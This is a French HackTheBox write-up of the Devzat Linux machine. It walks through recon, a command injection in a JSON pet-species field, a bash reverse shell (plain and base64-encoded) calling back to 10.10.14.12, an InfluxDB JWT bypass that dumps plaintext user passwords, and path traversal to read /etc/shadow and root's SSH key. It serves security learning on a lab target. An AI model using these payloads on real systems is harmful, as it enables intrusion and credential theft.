---
description: >-
  Devzat HackTheBox Medium Linux machine writeup covering Fuzzing Directory, Web Injection (RCE), abusing InfluxDB (CVE-2019-20933), and abusing Devzat Chat /file command (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Devzat HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/398" %}

{% hint style="warning" %}
**Skills:**

* Fuzzing Directory
* Web Injection (RCE)
* Abusing InfluxDB (CVE-2019-20933)
* Abusing Devzat Chat /file command (Privilege Escalation)
{% endhint %}

## Reconaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1072).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1073).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.118 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{CF84741D-A627-47F8-8A77-017BCB510C85}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80,8000)

<figure><img src="../../../.gitbook/assets/image (1074).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,8000 10.10.11.118 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{8C48E396-6576-4D02-848E-6E9624EE962A}.png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/{09F61A42-12D9-40E6-A2BF-C9D590BA2854}.png" alt="" width="539"><figcaption></figcaption></figure>

### Port 80

<figure><img src="../../../.gitbook/assets/{92A81E80-74DD-482C-B02A-DF1373F1953E}.png" alt=""><figcaption></figcaption></figure>

En utilisant `whatweb`, nous trouvons un email associé au site : `patrick@devzat.htb`.

<figure><img src="../../../.gitbook/assets/{43548105-F1F3-4359-966A-38CE8ED3CEFC}.png" alt=""><figcaption></figcaption></figure>

L'application nous informe également que nous pouvons utiliser le port 8000 pour se connecter via SSH pour "chater" :

```bash
ssh -l [username] devzat.htb -p 8000 
```

<figure><img src="../../../.gitbook/assets/{D8E0E08C-A019-4DC5-828A-96AD7819A30C}.png" alt=""><figcaption></figcaption></figure>

### Port 8000:

Nous essayons de nous connecter, mais un problème survient car une clé SSH est requise :

```bash
ssh -l jordan devzat.htb -p 8000
```

<figure><img src="../../../.gitbook/assets/{461B93F7-CC1F-47C1-BB0C-A41956EB4E7E}.png" alt=""><figcaption></figcaption></figure>

**Forcer temporairement l'utilisation de SSH-RSA :** Nous spécifions le type de clé SSH à utiliser pour cette session avec l'option suivante :

```bash
ssh -l jordan devzat.htb -p 8000 -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa
```

<figure><img src="../../../.gitbook/assets/{A5D15201-AAAA-44B0-AE8F-80F8568649BB}.png" alt=""><figcaption></figcaption></figure>

### **Projet Devzat (Chat SSH) :**

{% hint style="info" %}
Devzat est un serveur SSH personnalisé permettant de se connecter à un chat au lieu d'une invite de commande. Comme des applications SSH sont disponibles sur toutes les plateformes (y compris sur les téléphones), vous pouvez vous connecter à Devzat depuis n'importe quel appareil.
{% endhint %}

Voici une liste des commandes que l'on peut exécuter dans ce chat :

<figure><img src="../../../.gitbook/assets/{DDC3D6E6-EE09-49B0-B77B-C5F657272E5C}.png" alt=""><figcaption></figcaption></figure>

### Fuzzing **des répertoires :**

Nous utilisons `gobuster` pour énumérer les répertoires sur le site :

```bash
gobuster dir -u http://devzat.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Aucun résultat intéressant n'a été trouvé.

<figure><img src="../../../.gitbook/assets/{D4C83F5D-381A-4C8B-BD80-7957D492E754}.png" alt=""><figcaption></figcaption></figure>

### **Fuzzing des sous-domaines :**

Nous effectuons une recherche des sous-domaines avec `gobuster` :

```bash
gobuster vhost -u http://devzat.htb --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 | grep -Ev "403|302"
```

Nous découvrons le sous-domaine `pets.devzat.htb` et l'ajoutons au fichier `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/{B42D7365-A0D6-44EB-870D-E956F5E622C4}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4D4BC751-F848-47D2-81B1-86CA8C97ED95}.png" alt=""><figcaption></figcaption></figure>

## **Vulnerability (RCE) JSON :**

<figure><img src="../../../.gitbook/assets/{14323B7A-C54F-47DC-93DC-83FEE1258AC0}.png" alt=""><figcaption></figcaption></figure>

Nous avons la possibilité d'ajouter des "pets" avec leur espèce, ce qui permet une injection JSON.

<figure><img src="../../../.gitbook/assets/{461F2CF6-1420-4246-91B4-3ED3841F1DF8}.png" alt=""><figcaption></figcaption></figure>

Nous interceptez les requêtes avec Burp Suite et tentons de manipuler la requête en ajoutant une entrée avec le nom et l'espèce :

<figure><img src="../../../.gitbook/assets/{6ADC8897-4E6C-4673-931A-8CA6E6FC9D04}.png" alt=""><figcaption></figcaption></figure>

Cette entrée est interprétée, ce qui permet une injection.

```json
{
    "Name": "jordan",
    "Species": "jordan"
}
```

<figure><img src="../../../.gitbook/assets/image (1067).png" alt=""><figcaption></figcaption></figure>

Nous mettons en écoute les traces ICMP pour observer les communications et tester des injections de commandes :

```bash
sudo tcpdump -i tun0 icmp
```

Nous recevons un ping en retour, ce qui confirme la possibilité d'une exécution de commande à distance.

<figure><img src="../../../.gitbook/assets/image (1066).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous envoyons une requête avec `curl` vers notre serveur Python et recevons également une requête, ce qui confirme la vulnérabilité d'exécution de code à distance.

```bash
{
    "Name": "jordan",
    "Species": "test;bash -c "bash -i >%26 /dev/tcp/10.10.14.12/443 0>%261""
}
```

<figure><img src="../../../.gitbook/assets/image (1068).png" alt="" width="502"><figcaption></figcaption></figure>

### Reverse Shell

Nous tentons de créer un reverse shell :

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.12/443 0>%261"
```

Cependant, une erreur de sortie se produit.

<figure><img src="../../../.gitbook/assets/image (1069).png" alt=""><figcaption></figcaption></figure>

**Solution à l'erreur (reverse shell) :** Pour résoudre cette erreur, nous créons un fichier HTML contenant le reverse shell, que nous encodons en base64 :

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.12/443 0>&1
```

Nous convertissons ce fichier en base64 :

```bash
base64 -w 0 index.html
```

<figure><img src="../../../.gitbook/assets/{A7203B26-42E8-4A5D-93D3-68FDBBD2B9AE}.png" alt="" width="563"><figcaption></figcaption></figure>

Dans la requête, nous exécutons l'echo de la chaîne base64 encodée et la décodons avant d'exécuter le shell :

{% code overflow="wrap" %}
```bash
{
    "Name": "jordan",
    "Species": "test;echo IyEvYmluL2Jhc2ggCmJhc2ggLWkgPiYgL2Rldi90Y3AvMTAuMTAuMTQuMTIvNDQzIDA+JjEK | base64 -d | bash"
}
```
{% endcode %}

Une fois encore, nous mettons en écoute sur le port 443 et obtenons un shell inversé.

<figure><img src="../../../.gitbook/assets/image (1071).png" alt=""><figcaption></figcaption></figure>

#### **Traitement du terminal :**

Pour stabiliser notre session, nous utilisons les commandes suivantes :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation: <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

Nous constatons qu'une élévation de privilèges est nécessaire. Nous devons effectuer un pivoting pour obtenir l'accès au compte de l'utilisateur `catherine`.

<figure><img src="../../../.gitbook/assets/{EF5A21DE-32A7-4617-B4E1-A482FD19E514}.png" alt="" width="563"><figcaption></figcaption></figure>

#### Identification des Ports Ouverts

Tout d'abord, nous observons les ports ouverts en interne en utilisant la commande suivante :

```bash
netstat -nltp
```

Les ports ouverts sont :

* 8086
* 8443
* 5000

<figure><img src="../../../.gitbook/assets/image (1057).png" alt=""><figcaption></figcaption></figure>

### Redirection de Ports (SSH)

Nous redirigeons les ports internes vers notre machine d'attaque en utilisant la clé privée de l'utilisateur et en appliquant les bonnes permissions :

```bash
chmod 600 id_rsa
```

<figure><img src="../../../.gitbook/assets/{B119B674-F060-475A-B2E3-6B2B770BD1A1}.png" alt=""><figcaption></figcaption></figure>

```bash
sudo ssh -L 8086:127.0.0.1:8086 -L 8443:127.0.0.1:8443 -L 5000:127.0.0.1:5000 patrick@devzat.htb -i id_rsa
```

Nous utilisons ensuite `nmap` pour scanner les ports redirigés :

```bash
nmap -sCV -p5000,8443,8086 localhost -oN targeted
```

### Port 5000:

<figure><img src="../../../.gitbook/assets/{69CEF75F-40D1-417F-ACA3-029B008322D5}.png" alt=""><figcaption></figcaption></figure>

Nous constatons que ce port est lié au même service que celui trouvé sur le port 8000, ce qui ne nous permet pas d'exploiter davantage cette porte.

<figure><img src="../../../.gitbook/assets/{6459213A-204C-4E09-9877-D206807DE9E4}.png" alt=""><figcaption></figcaption></figure>

### **Port 8086 (InfluxDB)**

Le service sur le port 8086 est InfluxDB, version 1.7.5. Nous identifions une vulnérabilité de type RCE (Remote Code Execution) dans InfluxDB :

<figure><img src="../../../.gitbook/assets/{317A43DB-B062-4926-AC09-41A23065BA7F}.png" alt=""><figcaption></figcaption></figure>

**Vulnerability :** [CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933)

{% embed url="https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933" %}

{% hint style="info" %}
Cette vulnérabilité permet de contourner l'authentification en exploitant un jeton JWT dont le `SharedSecret` est vide (aka shared secret), ce qui nous donne accès à la base de données.
{% endhint %}

<figure><img src="../../../.gitbook/assets/{6EE18961-54B1-4819-A38C-D1338A4D6626}.png" alt=""><figcaption></figcaption></figure>

#### Accès à la Base de Données

Une fois connecté à InfluxDB, nous listons les bases de données disponibles:

```sql
SHOW DATABASES;
```

Nous sélectionnons la base `devzat` et explorons les données des utilisateurs. Nous commençons par lister les "mesures" (tables) :

```sql
SHOW MEASUREMENTS;
```

La table **`user`** contient des informations utiles. Pour explorer les colonnes de cette mesure, nous exécutons :

```sql
SHOW FIELD KEYS FROM "user";
```

Nous affichons ensuite les 10 premiers résultats pour la table `user` :

```sql
SELECT * FROM "user" LIMIT 10;
```

<table data-header-hidden><thead><tr><th width="357"></th><th></th></tr></thead><tbody><tr><td><strong>password</strong></td><td><strong>username</strong></td></tr><tr><td>WillyWonka2021</td><td>wilhelm</td></tr><tr><td>woBeeYareedahc7Oogeephies7Aiseci</td><td>catherine</td></tr><tr><td>RoyalQueenBee$</td><td>charles</td></tr></tbody></table>

Le mot de passe de l'utilisateur _catherine_ est **`woBeeYareedahc7Oogeephies7Aiseci`**, ce qui nous permet de récupérer le **flag** utilisateur.

### Flag user.txt :)

on reusis acceder et pivoter en tant que catherine

<figure><img src="../../../.gitbook/assets/image (1059).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 8443 (Devzat - Production)

Le port 8443 est dédié à une instance de Devzat en production. Nous constatons qu'un paramètre `file` permet de lister tous les fichiers du système en tant que root. Cependant, l'accès à cette fonctionnalité est protégé par un mot de passe.

<figure><img src="../../../.gitbook/assets/image (1060).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1061).png" alt=""><figcaption></figcaption></figure>

Nous essayons d'utiliser le mot de passe de _catherine_, mais cela échoue. Nous devons maintenant rechercher des fichiers que _catherine_ peut lire sur le système.

<figure><img src="../../../.gitbook/assets/{A4E497F5-2B49-410F-90C9-4D82F636AE17}.png" alt="" width="538"><figcaption></figcaption></figure>

### Recherche de Fichiers Accessibles par Catherine

Nous utilisons la commande suivante pour rechercher tous les fichiers lisibles par _catherine_ :

```bash
find / -user catherine -readable 2>/dev/null | grep -vE "cgroup|proc"
```

Nous trouvons deux fichiers `.zip` de sauvegarde :

* `/var/backups/devzat-main.zip`
* `/var/backups/devzat-dev.zip`

Nous téléchargeons le fichier de sauvegarde `devzat-dev.zip` et filtrons son contenu à la recherche de mots de passe. Nous trouvons un mot de passe utile : **`CeilingCatStillAThingIn2021?`**.

<figure><img src="../../../.gitbook/assets/image (1062).png" alt=""><figcaption></figcaption></figure>

Nous tentons ensuite d'utiliser ce mot de passe pour accéder au fichier `/etc/shadow` via le paramètre `file` :

```bash
/file /etc/shadows CeilingCatStillAThingIn2021?
```

Bien que le mot de passe soit correct, un **path traversal** est nécessaire pour obtenir un accès complet. Nous utilisons la commande suivante pour naviguer dans le système de fichiers :

<figure><img src="../../../.gitbook/assets/{C6E89116-9630-4D34-BF14-E095C90265CF}.png" alt=""><figcaption></figcaption></figure>

```bash
/file ../../../../etc/shadow CeilingCatStillAThingIn2021?
```

Nous réussissons à afficher le fichier `/etc/shadow` en tant que root.

<figure><img src="../../../.gitbook/assets/{C723D1E1-26FB-4AD1-88FB-08002433C16E}.png" alt=""><figcaption></figcaption></figure>

### Accès SSH en tant que Root

Enfin, nous utilisons un path traversal supplémentaire pour accéder à la clé SSH de root :

```bash
/file ../../../../root/.ssh/id_rsa CeilingCatStillAThingIn2021?
```

<figure><img src="../../../.gitbook/assets/{3A3E604C-9EA9-4A18-9120-5441BD424A2C}.png" alt="" width="563"><figcaption></figcaption></figure>

Nous téléchargeons la clé SSH et nous connectons en tant que root.

<figure><img src="../../../.gitbook/assets/image (1063).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (1064).png" alt="" width="470"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{63AAD6DA-228A-4E27-ACD2-B716091B8499}.png" alt="" width="542"><figcaption></figcaption></figure>
